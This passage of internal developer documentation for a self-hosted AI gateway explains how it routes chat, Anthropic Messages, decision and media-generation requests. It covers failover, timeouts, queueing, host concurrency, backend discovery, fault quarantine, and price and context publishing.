  keep-alive connection the backend had closed (`RemoteProtocolError`), a reset
  (`ReadError`/`WriteError`); all of them surface before the client saw a byte — and on
  llama-swap's "unable to start process" 502 (backend-local load failure,
  `_retryable_upstream_error`); other HTTP error statuses return as-is. ONE exception:
  a `ReadTimeout` on a `paid` or `anthropic` backend (`_bills_while_generating`;
  connected, sent, no answer within the 300 s read budget — it is most likely still
  generating) answers 504 instead of failing over, or the failover buys the same answer
  twice; on an unpaid backend it still fails over. An `anthropic` backend is NOT made
  `paid` for this: the scheduler puts unpaid before paid, so a flat subscription marked
  paid would sort behind every unpaid candidate of a mixed alias.
  `adapters._CHAT_TIMEOUT` is `httpx.Timeout(300, connect=10, pool=30)` — a scalar 300
  let a SYN-swallowing host hold the failover for five minutes. A `PoolTimeout` (the
  gateway's OWN shared pool exhausted, `max_connections` 200) is no backend's failure:
  503 + `Retry-After`, no failover (same pool for every candidate) and no fault row. Anything else an adapter
  raises is a clean 502 naming the backend (fault kind `error`, no failover — a bug
  reproduces), and `main._unexpected_error` turns any exception left over on `/v1/*`
  into a 502 through the HTTPException handler, so it is logged and `/v1/messages`
  answers in Anthropic shape instead of a raw 500 Claude Code shows blank. The adapter opens the upstream stream
  BEFORE answering, so streamed upstream errors carry their real status too. All busy → **park by default** (FIFO queue, per-alias `park_s`)
  until a backend frees, else 503; no client field. Before dispatch,
  **sampling defaults** are folded in two stages whose ORDER is the precedence
  (client > alias > backend; each stage only fills keys that are still absent):
  `_apply_alias_sampling()` in `route()`/`/v1/responses` applies the alias's
  `alias_sampling` (store settings, cached in `main.alias_sampling`), then
  `adapters._prepare()` applies the backend's `sampling_defaults` — there, so it
  is derived PER BACKEND and a failover re-derives it. Text endpoints only (never
  embeddings/audio). Rationale: a backend whose server samples with bare defaults
  (vLLM, no truncation sampler, temp ≈ 1) degenerates into token salad when a
  client sends no sampling params — measured 2026-08-10 on Infermatic/Anubis-70B.
  Also before dispatch, `_normalize_reasoning()` folds the client `reasoning`/`reasoning_effort` control
  to `off|on|None` and stashes it in `body["_reasoning"]`; the adapter strips all
  `_`-prefixed keys and runs `apply_reasoning` **per backend** on a copy of the
  body (so failover re-derives it). `/v1/responses` translates bodies and shares
  `_dispatch_or_park()` too (also parks, and normalizes reasoning incl. the
  Responses `{effort}` shape); `background:true` runs it async via the official
  Responses background mode (see below).
- **Messages** (`POST /v1/messages`, `POST /v1/messages/count_tokens` — the Claude
  Code frontdoor): `_messages_route()` authenticates (`x-api-key` OR `Authorization:
  Bearer` — Claude Code uses the former; both carry a GATEWAY key), folds
  `thinking:{type:enabled|disabled}` into `body["_reasoning"]` (an explicit client
  control beats the per-alias default, as on the chat path; honoured by translated
  backends only) and hands over to the SAME `_dispatch_or_park()`.
  `count_tokens` for a chat backend is answered from the bridge's estimate BEFORE
  dispatch, so sizing a context never queues for an in-flight slot. Deliberately no
  `_apply_alias_sampling()` here: Claude Code sends a complete request, and a
  chat-shaped `min_p` would 400 against Anthropic. Errors are re-shaped to
  `{"type":"error","error":{…}}` — Claude Code reads `error.message` and renders a
  FastAPI `detail` body as blank. Routing filters candidates by `serves_path()`, so
  an Anthropic backend is invisible everywhere else and an alias served only by
  such backends answers `404 … reachable through POST /v1/messages only` instead of
  a misleading 503.
- **Decisions** (`POST /v1/systemone`, System One — `{model, state, questions}` in, a
  probability per option out): `main.systemone` authenticates through `gate_request`
  (allow-list + quota, like chat), drops `stream` and hands over to the SAME
  `_dispatch_or_park()` with a park deadline of at most `_DECISION_PARK_S` (2 s, or the
  alias's shorter `park_s`; parking off → the usual immediate 503): the caller
  (Anima-Versa) waits 2-6 s and then falls back without a model, so parking it behind a
  long chat job only produces an answer nobody reads. No `_apply_alias_sampling()`, no
  `_normalize_reasoning()`, and `OpenAIAdapter._payload` returns the body bare for this
  path — the state is user content that must reach the model unchanged.
  `OpenAIAdapter.dispatch` re-targets `call.url` through `adapters.decision_url`
  (llama-swap → `/upstream/<model>/v1/systemone`, a cloud backend → OpenRouter's
  Decisions API `/alpha/decisions` — the path Anima measured with 1,284 calls without an
  error, 2026-10-18; its `/v1/systemone` is untested — any other LAN server →
  `/v1/systemone`) and runs `_dispatch_once` with `_DECISION_TIMEOUT` (read 30 s) on a
  cloud backend — a decision answers in ~0.3 s, and a hung call would hold a slot chat
  shares — and `_DECISION_TIMEOUT_LAN` (read 90 s) on a LAN server, whose first call
  loads the model (2026-10-31: laya 28.8 s, openjev-4b > 30 s; with 30 s every cold
  start was a 503 plus a `timeout` fault row). Stats/cost are the plain path's (`usage.cost` via
  `reported_cost`), recorded under `/v1/systemone` (an `llm` row in LLM Calls). Tokens:
  OpenRouter's Decisions API names them `input_tokens`/`output_tokens`, so
  `OpenAIAdapter._usage_of` falls back to those when `prompt_tokens`/`completion_tokens`
  are absent (live 2026-10-31: cost booked, tokens 0 before the fallback).
- **Generation** (`POST /v1/generations`, and the OpenAI shims
  `/v1/images/generations` + `/v1/images/edits`): `get_gen_routes(alias)` resolves
  an alias via the **separate** generation store (`image_models`/store), or a direct
  NanoGPT/Venice media catalog ID when no alias exists, filtered to enabled+healthy backends
  (`adapters.cand_kind` == `adapters.backend_kind`); LoRA-aware preference +
  busy→park. Everything the ROUTER reads off a candidate's workflow (image slots for the
  `images` filter and the shims, the params refusal, the schema) goes
  through `adapters.cand_workflow` — `workflow_json`, else the `workflow:` FILE the adapter
  loads, else None = unknown, which filters nothing: reading a path alias as `{}` dropped
  every reference image (`test_gen_inputs.py`); a
  `jobs.py` job runs via `adapter.generate()` — ALWAYS as a tracked task in
  `_gen_tasks` (`_spawn_gen`); a sync request just waits for it (`_run_gen_sync`,
  `asyncio.wait`, so the job row owns the outcome). A queued/running job can be cancelled:
  `cancel_generation` marks the row failed FIRST (terminal states are final in `jobs.py`),
  then cancels the worker task, whose adapter stops its OWN prompt (`_stop_prompt`) and
  whose CancelledError arm records a created cloud task on the row; `adapter.cancel(job_id)`
  is the targeted fallback when no worker task exists.
- **Independent generation jobs:** each request runs one alias through `_run_job`.
  Automatic alias handoff was removed on 2026-10-10, together with its configuration,
  execution hooks, editor and stage metadata; there is no compatibility path.
  Shrinking or rigging remains available as a separate request. The caller downloads
  the mesh and submits it via the target alias's normal `files.input_mesh_path`
  upload, supplying that alias's parameters explicitly. Jobs do not forward params,
  merge artifacts or transfer backend slots. Each job owns its routing, cancellation,
  outcome and cloud billing. FBX consumers must retain and bind texture files from
  the mesh job themselves. Normal ComfyUI file uploads resolve against the explicit
  backend `comfy_input_dir`; that setting is not an output handoff mechanism.

## Routing rules (`resolve_routes`/`get_gen_routes` + `alias_entry`)

A backend is a candidate only if enabled, healthy, **not busy** (in-flight cap),
maps the alias, and exposes the resolved model. Recurring concepts:

- **Route index** (`_route_index` + `rebuild_route_index()`): alias→candidates and
  bare-model-id pass-through are **precomputed** (insertion order, no sort);
  `resolve_routes()` evaluates the live flags (healthy/busy/draining) per request and
  applies the scheduler ordering — unpaid before paid, then fastest (`backend_tps` /
  `gen_speed`), unmeasured first. A media alias+backend's `gen_speed` is the MEDIAN of
  its last 3 successful runs (`scheduler.speed_runs`/`speed_of_runs`; boot seed
  `jobs.gen_speed_runs`): the old 0.3-EMA on an all-time-average seed kept Qwen2.1 on the
  rtx-4070 ranked last (163 s) a day after it went from ~233 s to ~60 s — dx10-02 (120 s)
  got the jobs (2026-11-14; `test_scheduler.TestSpeedRuns`,
  `test_job_run_time`). One cold start moves the median nothing; a real change wins after
  two runs. A freed backend takes the waiter the scheduler
  designates for it (`scheduler.designated_taker`: overdue > same type key > oldest;
  `affinity_max_wait_s`, default 120, Server tab). `priority` routes nothing any more —
  it only keeps the backend LIST order stable. Rebuilt by `rebuild_backends()`/`rebuild_virtual_models()` and on every
  discovery model-set change — never mutate `backends`/`virtual_models` outside
  those functions or the index goes stale.

- **Aliases** (`virtual_models`): string (same everywhere) or per-backend dict whose
  value is a model id (old entries may still be `{model, priority}` — `alias_entry()`
  parses that shape, the priority is ignored).
- **Backend prefixing** (`split_backend_prefix`): `<backend>/<model>` pins that
  backend; a bare id/alias goes through the scheduler. `local: true` *also* lists models
  bare (cross-backend implicit alias). `model_prefix` toggles prefixed listing.
- **`current`** (`adapters.CURRENT_MODEL`, llama-swap only): `<backend>/current`, or
  `current` as an alias's per-backend model, resolves to a model the backend has
  ALREADY loaded — never loads one. `backend_running` holds `/running` as
  `adapters.parse_running` reads it (`kind` embedding/rerank/chat from the llama-server
  flags in `cmd`); a key there is what makes `current` routable (`main._is_current`, so
  `rebuild_route_index` also rebuilds when `/running` appears or vanishes), and a
  backend that LISTS a model named `current` keeps it. The index stores the placeholder;
  `resolve_routes` picks per request (`adapters.pick_current`: the endpoint's kind —
  `/v1/embeddings` embedding, else chat, because llama-swap keeps bge-m3 loaded beside
  the chat model — ready over starting, the served set so the model filter holds,
  `backend_last_key` among equals) and DROPS a backend with nothing suitable from ready
  AND busy: a busy backend with the right model parks the call, an idle one without
  it must never take it. Freshness: `_dispatch_or_park` and each park-loop wake
  `await _refresh_loaded(alias)` BEFORE `resolve_routes` (a live `/running`, 2 s; a
  failed query keeps the last list) — never between resolve and dispatch, where the
  in-flight claim stays await-free. Nothing loaded anywhere → `_nothing_loaded_error`'s
  503 naming the backends. Allow-list: a whole-backend grant or the exact
  `<backend>/current`, never a single model id. `_loaded_info` → `loaded` in `/health`,
  the Backends tab and the Dashboard panel (`admin._loaded_text`). `test_current_model.py`.
- **Concurrency/busy** (`backend_inflight`, `backend_busy`): incremented in
  `dispatch()`/`generate()`, decremented on completion incl. the streamed `finally`.
  A generation job claims in `_run_job` with the busy check right before
  `_inflight_inc` (no await between) and the `try` that releases the slot right after
  it — the candidate list is computed several awaits earlier and a failover target was
  never checked, so both overran `max_concurrent`, and a cancel landing in an await
  between claim and `try` leaked the slot for good. A candidate busy at claim time is
  skipped; if that leaves the job unfinished, `_run_job` returns False and the job parks
  again (`_run_gen_now` → `_run_gen_parked`) with its `state` — tried backends, attempts,
  execution faults — carried over.
  **Host-level concurrency** (backends v2 phase 3; replaced the per-account
  `concurrency_group`): a v2 host row may carry `max_concurrent` (cap on the SUM of
  in-flight over ALL its facets), `parallel_facets` (absent = true; false = while any
  facet has in-flight work, every OTHER facet is busy) and `discovery_interval_s`
  (default for facets without their own, in `discovery_interval`). `rebuild_backends`
  reads them from ONE `store.list_backend_hosts()` snapshot into `backend_host_row`
  (bid → row name) and `host_rows` (row name → settings + facet bids) — never onto
  the flat backend dicts, which a console save writes back. `backend_busy` checks the
  facet's own cap (incl. the global default) first, then the host sum, then
  exclusivity; it stays synchronous and await-free (it runs between resolve and
  `_inflight_inc`). The host sum counts every facet of the row regardless of
  enabled/draining — disabling or draining a facet does not finish its running
  requests, so a save must not free the slot they still hold. A streamed LLM
  response holds its slot until the body ends or is closed. Config-only backends
  have no row and therefore no host settings; a host without settings behaves as
  before. `/health`, the routing snapshot and `gateway_info` carry read-only
  `host_row`/`host_max_concurrent`. `store.set_backend_host_fields` is the only
  writer (unknown keys / invalid values / missing row → ValueError); the facade writes
  rewrite the whole row, so the keys survive upserts, deletes and facet moves (they
  stay with the ROW). `store.migrate_concurrency_groups` (run by `init` after the v2
  migration, marker `concurrency_group_migrated`) turns a group whose members all sit
  in one row into that row's `max_concurrent` (lowest finite member cap — own value,
  else the STORED server default; a config.yaml default is not visible to the store —
  unless the row already has one) and only warns for a group spread over several rows
  (the account-wide cap no longer applies there); the field is removed from every
  facet and from the legacy table. `test_host_concurrency.py` pins it.
- **Power switch-off** (`_power_draining`, see `power.py` above): draining for LLM
  routing and for every generation job admitted AFTER the click; a job admitted BEFORE
  it keeps the backend (`_gen_routes(…, admitted)` / `_power_keeps`), and a new job
  whose only candidate it is gets "<backend> is being switched off" at once.
- **Re-routing onto a returning backend**: waiting work is never pinned to the
  backend it queued for. `refresh_backend` calls `_notify_slot_free()` on DOWN→UP
  and on a model-set change (parked calls re-evaluate); `apply_backend_change` and
  `cancel_drain` do the same; parked gen jobs re-resolve routes every 2 s. The slow
  part was NOTICING, so `health_loop` polls backends concurrently (a sequential loop
  added every dead backend's connect timeout to the cycle) and `fast_probe_loop`
  re-polls only UNHEALTHY backends every `fast_probe_interval_s` (default 3, Server
  tab, 0 = off) while `_capacity_wanted()` — `_parked` non-empty, or a gen park loop
  pinged `_gen_wait_ping()` within 5 s. A TIMESTAMP, not a counter: a cancelled job
  task cannot leave a phantom waiter. `_probing` guards against two concurrent polls
  of one backend. The fast probe skips `adapter.remote()` backends (vendor APIs and
  RunPod: `cloud` or a non-LAN url, `adapters.is_lan_url`) — "restarted outside the
  gateway" is a LAN event, and a DOWN NanoGPT was asked six catalogs every 3 s.
- **Discovery cadence** (2026-10-13): `health_loop` is a 1 s scheduler, not a shared
  cycle. `_start_due_polls` starts one task per due, idle backend (`_poll_tasks` holds
  the reference; `_poll` records `_polled[bid] = (end, adapter)`), so a slow backend
  delays nobody — with one cycle, NanoGPT's 60 s catalog timeout would have stretched
  every LAN poll and ComfyUI's stuck watchdog (≥ 2 checks in 90 s) to a minute.
  `_poll_is_due`: never polled, or the adapter instance changed since (a saved
  url/key/filter — `build_backend_adapters` keeps an unchanged backend's instance, so
  `apply_backend_change` now polls only what a save touched), or
  `discovery_interval(b)` is up: the backend's own `discovery_interval_s`, else its
  v2 host row's (`host_rows`), else `adapter.discovery_interval_default()` — None (= `health_check_interval`) for LAN
  backends and ComfyUI/RunPod, `CLOUD_CATALOG_INTERVAL_S` 600 for non-LAN OpenAI/
  Anthropic, NanoGPT and ArliAI, `CLOUD_BALANCE_INTERVAL_S` 300 for Meshy/Tripo. A
  DOWN backend is due after `min(interval, health_check_interval)`, so a vendor
  outage does not keep it out of routing for a catalog interval. Boot starts the
  first round through the same scheduler and waits at most `_BOOT_DISCOVERY_WAIT_S`
  (10 s) for it. Measured cause: NanoGPT's direct API host answered its catalogs in
  1–18 s against a 5 s timeout — DOWN 17 % of 36 h, 259 outages — and 25–30+ s an
  hour later; hence also `_NANOGPT_DISCOVERY_TIMEOUT = 60`. `_classify_error` appends a transport
  error's `METHOD /path` (never the query) to the fault detail; those rows used to read
  only "ReadTimeout". `test_discovery_cadence.py` pins all of it. `_run_job` re-points the job row (`jobs.set_backend`) at the
  backend that actually claims it — a parked job routinely lands elsewhere, and a row
  naming the wrong backend sends you reading the wrong ComfyUI's log.
- **Parking** vs 503: "all busy" is distinguished from "no backend" — only the
  former parks (the default). The queue is `_parked` (rich entries: alias, source,
  deadline, `asyncio.Event`); `_inflight_dec`→`_notify_slot_free` wakes all in FIFO
  order so the oldest eligible claims the freed slot (the invariant: dispatch's
  `inflight_inc` runs with no `await` between it and `resolve_routes`). Park time
  per alias via `alias_park_s` (store `alias_park` + config), else `park_timeout_s`
  (default 60); `0` disables. Timeout → 503 + `Retry-After`. "Parked calls" panel
  on the Dashboard. The media counterpart is `max_queued_gen` (Server tab, default 200):
  `run_generation` refuses a new ASYNC job with 503 once `_gen_tasks` holds that many
  (sync jobs hold a connection and cap themselves), and `_clamp_ttl` caps a client's
  `ttl_s` at `jobs.max_ttl_s` (default 7 days) — `test_gen_limits.py`.
  Generation parking and Responses background workers also use the global
  `park_timeout_s` from Server → Runtime, without chat-alias overrides. The old hidden
  600 s async limit is removed: it silently expired jobs despite a 3600 s UI setting.
  Each queued job snapshots its wait limit for a consistent deadline and error.
  `test_gen_park_time.py` guards dispatch after 600 s, configured expiry and zero wait.
  **Async chat has no OpenAI spec** — async lives on the Responses
  background mode: `POST /v1/responses {background:true}` → `resp_<jobid>` queued →
  `GET /v1/responses/{id}` poll → `POST …/cancel`; the worker (`_run_bg_response`)
  parks in the same queue (jobs.py task `response`).
- **LoRA-aware generation routing**: a backend lacking a requested LoRA is dropped
  from candidates (decided over all candidates incl. busy → parks for the
  LoRA-backend rather than spilling); a LoRA on no backend is ignored (the normal
  ordering wins); an explicit `backend` force is never overridden. Per-backend LoRA sets
  come from discovery (`backend_loras`).
- **`retries` limits the failover, not the choice**: an alias's `retries` = how many
  backends ONE job may run on (1 + retries; blank = all). `_run_job` enforces it over
  `tried` (`_gen_attempt_cap`; a lost claim and a re-park keep the count, and the park
  loop reports instead of waiting once it is used up). `_gen_routes` does NOT cut its
  lists: it used to keep only the 1+retries fastest, so a free slower backend never
  existed for `_gen_pick`, the LoRA eligibility, the queue designation or the power
  waiter count — Qwen2.1 (`retries: "1"`) with a client LoRA waited for a busy box while
  the free rtx-4070 held the LoRA (2026-11-14, job 98ed4ce0;
  `test_gen_retries_failover.py`). The same cut once made a force pin to a slower
  backend 503 (2026-11-12, MiniMax-H3-Image → rtx-3090); the pin filters in
  `_gen_routes(…, force=)` and `_gen_pick`, the park loop, `_entry_can_use` (memo keyed
  alias + keeps + pin) and the power-switch-off waiter count all pass it in
  (`test_gen_pin_retries.py`).
- **Model-sync gate** (managed hosts): `main.modelsync_gate(backend, alias)` inside
  `_gen_routes` — a `comfyui` backend attached to a managed host (backend → `host` →
  controller → service, R-W7; by backend NAME the lookup finds nothing) whose
  `is_alias_ready(bid, alias)` is False (before the first plan, outside `syncing|ready`, a
  file missing, a block) leaves `ready` AND `allc`: an alias with other candidates runs
  there, one without gets `_gen_pick`'s 503 carrying the gate texts (`models for
  <alias> are syncing on <backend> (12.3 of 31.0 GB)` / `… blocked on <backend>:
  <reason>`) instead of "no healthy backend" about a backend that is UP. The waiter
  designation, a force pin and `_entry_can_use` inherit it through `_gen_routes`.
  In-memory only (`is_alias_ready`/`alias_status` do no I/O) —
  it runs per waiter × backend in a worker thread. While gated, an alias that runs only
  on managed hosts (`_gated_only_aliases`) reads its schema, image slots and LoRAs empty
  (`host_view`'s `gated_only` says so on the
  card); a job already PARKED when its alias becomes gated still fails with the generic
  text. `test_modelsync_routing.py`.
- **Execution-fault quarantine** (`scheduler.exec_fault_*`, state `main.gen_exec_faults`
  keyed `alias|bid`): a generation backend that ANSWERS but cannot EXECUTE is invisible
  to every other signal — discovery only calls `/object_info` so `backend_healthy` stays
  True, and the executor watchdog only sees a STUCK queue while this one drains fine,
  turning every prompt into an error in seconds. It was also self-reinforcing: a
  candidate that never succeeds never gets a `gen_speed` sample, so it kept the
  unmeasured **probe-once** head start and won the ordering again on the very next
  retry (measured 2026-09-03 on comfyui-strix — a torch/ROCm update broke
  `flux_time_shift`, so every Flux/Krea2 model load died while two healthy backends sat
  idle and four consecutive user retries all landed on the broken one). So: an
  execution error now **fails over to the next candidate** (never a repeat on the same
  backend — it reproduces; `self_retries` stays a connection-path thing), and a fault is
  charged ONLY once a later candidate succeeded on that same job — the difference
  between "this backend is broken" and "this request is broken". When they all fail
  alike nobody is charged and the report names the execution error plus the backends
  that shared it, never `_gen_exhausted_msg`'s "unreachable". Two consecutive charged
  faults quarantine that `alias|backend` for `EXEC_QUARANTINE_S` (900 s): it leaves
  `ready` but stays at the END of `allc`, so the job PARKS for a healthy backend
  instead of 503-ing and a failover can still reach it as the last resort — and if
  EVERY candidate is quarantined the quarantine is ignored entirely (a blocked alias is
  worse than a slow one). One success clears the record; `exec_probed` outlives the
  window on purpose, or the expiry would hand the head start straight back. Surfaced as
  `quarantined` in `/health` + the Backends tab, which it must be: unlike the fail rates
  this one really does change routing. **A CLOUD candidate is excluded from the failover**
  — a billed task may have failed AFTER creation, and re-running the job would buy the
  same mesh twice (the invariant `tripo.py` protects). The same holds for the
  FAILOVER-class errors a cloud task raises after it exists (`_poll`'s ConnectionError
  past `disconnect_grace`, its `max_wait` TimeoutError, a create POST whose answer was
  lost — `_create` marks that `create_unconfirmed` on the trace): `main._billed_cloud_task`
  makes them FINAL in `_run_job` — no self-retry, no next
  candidate, the row names the task id and that it may still run at the vendor. Only
  `CloudTaskRetryable` (vendor-side, zero credits) still retries. A cancelled job's
  CancelledError arm writes the trace too (`jobs.merge_meta`), so a cancelled cloud row
  still names the task the vendor bills. Covered by
  `test_gen_quarantine.py` + `test_run_job_failover.py`.
- **Context windows**: every `/v1/models` entry carries `context_length` when known
  (`main.model_context` → `adapters.model_context_for`: the backend's `model_context`
  `glob=tokens` rules first, then what discovery LEARNED — `adapters.extract_context`
  over the listing, plus for llama-swap each LOADED model's `/upstream/<m>/v1/models`;
  kept in `backend_context`, merged by `merge_learned_context`, persisted like
  `backend_models`). A bare id or alias publishes the MINIMUM over its backends.
  Unknown = absent, never 0. Clients that find none assume a default (Oh My Pi 128k)
  and their over-long prompts 400 at the backend — `test_context_length.py`.
- **Prices before a request** (`main.model_price` → `adapters.model_price_for`): the
  backend's `model_pricing` `glob=in/out[/cache_read[/cache_write]]` rules (USD per 1M)
  first, then the discovered `backend_pricing` (a negative listed rate — OpenRouter's
  `-1` for router models like `openrouter/auto` — is unknown), then 0 on an UNPAID backend; a paid
  backend without either is None = unknown, never 0 (a client budgeting by "free" is the
  silent failure). `main.price_info` resolves a catalog id to its (backend, real model)
  pairs like the context figure does and summarizes them (`adapters.summarize_prices`:
  per field `[lo, hi]` + `unknown`). `/v1/models` publishes `pricing` in OpenRouter's
  per-token string schema (`adapters.openrouter_pricing`, no exponents — normalize_pricing
  reads it back) at the DEAREST candidate, and omits it when any candidate is unknown.
  `_cost_usd` books through `model_price` too, so a rule prices LLM Calls as well. The
  console shows `llm_backends_info()["prices"]` per backend (alias editor) and
  `price_info` per picker id (Chat Playground, plus a chars/4 request estimate in JS);
  an unknown candidate renders the upper bound open (`$0–?`). A rule line that does not
  parse is refused on backend save (it would otherwise silently drop to "unknown") —
  `test_model_pricing.py`.
- **Media from-prices** (`mediaprice.py`, pure): `from_price(kind, cand, backend)`
  reads the cheapest request off the provider's catalog — NanoGPT `pricing` (field
  groups per image incl. TURBO speeds, per run incl. variants, per generation, per
  video, per second; a long-tail fallback over `per_video`/`base_price*`/`…per_second…`
  keys that SKIPS surcharge and setting keys — a reference-video rate is not the base,
  and `default_frames_per_second: 24` once read as "$24/s"), Venice
  `model_spec.pricing` (upscale ignored), Tripo/Meshy credit tables, RunPod
  `cost_per_hour`; unpaid → free, otherwise None = unknown. `main.media_price_info`
  resolves a media id like `_gen_routes` but without health filters and takes
  `cheapest` over the candidates; `/v1/models` publishes `pricing.request` (the
  cheapest per-request floor, one worker thread for the whole listing) only when every
  candidate has a floor — `test_media_pricing.py`.
- **Per-backend model allow/deny** (`models_allow` / `models_deny`, comma-separated
  globs): `adapters.filter_models` narrows what discovery found — allow first (empty =
  keep all), then deny removes from the rest, so DENY WINS and "`gpt-*` except
  `gpt-*-embed`" is two lines instead of an enumeration. Applied in
  `main.refresh_backend` on `caps.models`, NOT in `extract_models` (that is the openai
  path only): so it holds for every backend type — a ComfyUI backend's checkpoint list
  shortens by the same two knobs — and it runs BEFORE the `changed` compare, the persist
  and `rebuild_route_index()`, so `/v1/models`, routing, alias candidates and the Mapping
  dropdowns all read the one filtered set. The filter is otherwise INVISIBLE (a typo'd
  whitelist leaves the backend healthy and routing nothing, and every symptom points
  elsewhere), so `backend_model_counts` records what each poll measured and
  `_model_filter_info` publishes `models_filtered: {kept, total}` to `/health` + the
  Backends tab, which badges `filtered 3/6` and, at zero, `0 models — filter matches
  nothing`. A backend that never polled publishes NOTHING — `(0, 0)` derived from an
  empty set would badge an unreachable host as a filter mistake. `test_model_filter.py`.
- **Per-backend extra models** (`models_extra`, comma-separated EXACT ids, no globs —
  there is nothing for a pattern to expand against when discovery never saw the name):
  `adapters.add_model_extras` is the one knob that ADDS to the discovered set, because a
  filter can only ever subtract and routing checks `real in backend_models[bid]` in three
  places — so a model the backend SERVES but does not LIST is unreachable by every name,
  alias and `backend/model` prefix alike. Measured 2026-09-11 on npu-strix: FastFlowLM
  answers `/v1/embeddings` (768-dim, and it IGNORES the `model` field — three different
  names return the identical vector) and `/v1/audio/transcriptions` while `/v1/models`
  and `/api/tags` return the 36 chat models only, so its Embedding-Gemma and
  Whisper-V3-Turbo simply did not exist for the gateway; that also makes the whisper
  model `_whisper_route()` looks for reachable, moving voice-reference transcription off
  the gateway's CPU faster-whisper. Applied in `main.refresh_backend` right AFTER
  `filter_models` and AFTER `backend_model_counts` is written: after the filter so a
  narrow whitelist cannot take the extras straight back out (otherwise the two knobs
  would have to be kept in sync), after the counts so `kept/total` keeps describing what
  the filter did to what the poll MEASURED. Only a SUCCESSFUL poll publishes them — an
  unreachable backend advertising a model is a 503 waiting to happen. The verdict is
  `models_added: [ids]` in `/health` + the Backends tab (`+2 listed manually`),
  deliberately NOT named `models_extra`: that key carries the config string for the
  editor to pre-fill, and one key cannot be both (the form needs the string always, the
  badge needs the measurement only when there is one). A typo'd id fails the other way
  round from a filter typo — it routes, looks healthy, and dies at the backend.
  `test_model_filter.py`.
- **Decision models** (`decision_models`, globs; `main.serves_model`): a decision model
  answers `adapters.DECISION_PATH` (`/v1/systemone`) ONLY, and only a decision model
  answers it — a chat body at a decision model, or a decision body at a chat model, is an
  upstream 400 at best and on OpenRouter a billed one. Checked per candidate in
  `resolve_routes` (both the pinned and the index branch) next to `serves_path`, so one
  alias may map both kinds and each endpoint finds its own. Membership is DISCOVERY state
  (`backend_decisions[bid]`, `Capabilities.decisions` ∩ the filtered `caps.models`, kept
  while the backend is down like `backend_models`), not a live glob match: OpenRouter
  lists decision models only under `/v1/models?output_modalities=decisions`
  (`OpenAIAdapter._decision_listing`, asked only when `decision_models` is set and the
  backend is not LAN — a LAN llama-swap lists them with the rest and polls every few
  seconds), and an entry whose listing names output modalities must name `decisions`
  (`is_decision_entry`) — otherwise `decision_models: "*"` would turn every OpenRouter
  chat model into a decision model. The decision listing is merged into models, pricing
  and context; a failed fetch keeps the last good one (`_decision_cache`) rather than
  dropping the models until the next 10-minute catalog poll. A refusal names the other
  endpoint (`decision_refusal`, via the same `_name_candidates` that
  `anthropic_only_candidates` uses, `current` excluded — its kind changes with every
  swap); down/busy stays 503. The kind is `decision` in `main._backend_model_types`
  (checked before catalogs and provider metadata, so nothing calls it `chat`): that one
  place makes `/v1/models?type=decision` list decision models and the aliases mapping one,
  keeps them out of `?type=chat`, and gives the console's alias picker its `decision`
  bucket. A decision call also drops the legacy `park` field, like `route`. `test_decision_models.py`.
- **Allow-list filtering**: `/v1/models` authenticates the caller and filters by
  their allow-list (entries may be aliases, model ids, or **backend names** =
  all that backend's models); image aliases are included; `?type=chat|decision|image`.
  The user editor's "all chat / all image / all backend" boxes store GROUP TOKENS
  (`main.GRANT_ALL_CHAT` `@chat`, `@image`, `@backends` = `admin._GRANT_TOKENS`),
  resolved per request by `_expand_grants`/`_model_allowed` — ticking "all" used to
  store a snapshot of today's names, so an alias or backend added later was silently
  refused; saving drops the member names a token covers (`admin._normalize_grants`).
  `GET /v1/models/{id}` applies the same grant (`_model_allowed`) and answers outside it
  with the unknown-model 404, so a restricted key cannot probe what exists
  (`test_model_lookup_allow.py`).
- **Alias/model-name collisions** (`alias_model_conflicts`): surfaced in the
  Input & Routing tab, split `covered` vs actionable `shadowed` (`/health` carries
  the shadowing entries only).
- **Host coordination** (every box with a ComfyUI backend — the LLM-vs-media policies
  matter on SHARED boxes, the VRAM policy on all; `docs/host-coordination-plan.md`):
  a backend's host is its backends v2 ROW (phase 4, ONE notion of host in main):
  `rebuild_backends` sets `backend_hosts[bid]` = the row name and `host_backends` =
  row → [bid], so "shared" (`_shared_host`: an LLM and a ComfyUI in one row) follows
  membership, never URLs — two facets on one IP in DIFFERENT rows are not shared, an
  LLM and a ComfyUI in one row are whatever their URLs. A config-only backend (no row —
  since the one-time config.yaml import only an entry the import could not take)
  keeps the legacy string `backend_host(b)` (explicit `host` field, else URL IP) — and
  a row whose `group_key` equals that string claims it, so a config LLM beside a store
  ComfyUI on one box stays shared (host-row CAPS stay store-only, `host_rows`). Shown
  in `/health` (`hosts`) and the Backends table (summary `host` = row name; `host_key` =
  the legacy string, what a NEW backend created by the legacy rule matches rows by). A backend attached to a managed
  host carries the host's NAME as `host` (the attachment — R-K2, hostctl, ports — reads
  that FIELD, never the row), and a new one joins the managed host's linked row by the
  legacy rule — never the `127.0.0.1` of their tunnel URLs, which would lump every
  rented VM together with the gateway box. An EXISTING backend whose `host` field is
  changed to a managed host stays in its row (membership is explicit; `move_facet`).
  Faults record the row name as `host` from then on (older rows keep the IP).
  Per-host policies (label + flags ON THE ROW, cached `hosts_meta` = row name →
  `store.host_meta`, rebuilt from the same snapshot as the maps; `apply_hosts()`
  re-reads it after a console host save):
  chat candidates on a host with a RUNNING media job sort LAST in `resolve_routes`
  (never dropped; flag `avoid_llm_during_media`, default on);
  opt-in `llm_unload_before_media` GETs llama-swap `/unload` first.
  **VRAM is freed BEFORE a job, not after it** — ComfyUI never releases its model
  cache by itself, and at job END nobody knows yet what comes next, so the answer
  was always guessed. At CLAIM it is known: `_claim_gen_backend(backend, key, vram_key)`
  records the affinity key `backend_last_key` (media: the alias) and, when what the GPU
  HOLDS (`backend_vram_key`) differs from what the request will LOAD, AWAITS the free
  before the prompt goes out (`scheduler.free_vram_before_job`, pure +
  `test_scheduler.py`; host flag `comfy_free_before_job`, default on for EVERY ComfyUI
  box). What it loads is the **model-set key** — `scheduler.model_set_key` over the
  workflow's loader nodes (class /load/ minus image/mask/mesh/path loaders; only their
  STRING-valued weight inputs — name/model/ckpt/unet/clip/vae/gguf — never node
  ids, links, dtype/device/`keep_models_loaded`, and never LoRA names: ComfyUI swaps a
  LoRA on the loaded weights, keying on it reloaded Qwen on every Turbo switch, 2026-11-13), computed by
  `ComfyUIAdapter.model_set_key(req)` AFTER pins, the LoRA list/cascade and the mapped
  params, so the request is built before the claim. The alias was the key at first and
  is wrong both ways: `img2mesh-trellis2_high`/`_low` both load `microsoft/TRELLIS.2-4B`
  and were freed+reloaded on every switch, while a mapped model choice under
  ONE alias never freed. Alias stays the FALLBACK (no loader recognised) and the
